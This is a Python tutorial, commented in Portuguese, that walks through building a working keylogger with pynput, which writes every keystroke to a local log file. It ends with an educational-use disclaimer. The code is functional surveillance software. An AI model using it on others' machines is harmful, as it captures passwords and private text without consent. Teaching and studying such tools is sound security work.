# Criação de keylogger, Um keylogger é um software ou dispositivo de hardware capaz de registrar as teclas pressionadas em um teclado. Esse tipo de tecnologia pode ser utilizado em pesquisas de segurança, auditorias autorizadas e também em atividades maliciosas.

# Começamos importando a biblioteca pynput, que permite trabalhar com eventos de dispositivos de entrada, como o teclado. Ela possibilita identificar eventos de pressionamento e liberação de teclas.

from pynput import keyboard

# Criamos um conjunto chamado IGNORAR, no qual podemos definir determinadas teclas que serão desconsideradas durante o processamento dos eventos.

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

# Criamos uma função chamada on_press, responsável por receber os eventos de pressionamento do teclado e executar as instruções definidas em seu interior.

def on_press(key):

# Dentro da função, utilizamos o bloco try para tentar acessar o atributo char, que representa o caractere associado a determinadas teclas.

    try:

# As teclas comuns, como letras, números e símbolos, podem possuir um atributo chamado char, que permite representar seu conteúdo textual.
        
        with open("log.txt", "a", encoding="utf-8") as f: 
            f.write(key.char)

# Nem todas as teclas possuem um atributo char. Algumas, como Enter, Espaço, Tab e Backspace, são representadas por identificadores específicos.

# Para lidar com situações em que o atributo esperado não está disponível, utilizamos o bloco except, tratando a exceção AttributeError. 

    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass
            else:
                f.write(f"[{key}] ")

# O keyboard.Listener é responsável por receber os eventos do teclado e encaminhá-los à função definida no parâmetro on_press.               
                   
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()

# O método listener.join() mantém o programa aguardando enquanto o listener estiver em execução.

# AVISO: Este material foi desenvolvido exclusivamente para fins educacionais e estudos de cibersegurança, devendo ser utilizado somente em ambientes controlados, com autorização adequada e sem coleta de informações pessoais ou credenciais de terceiros.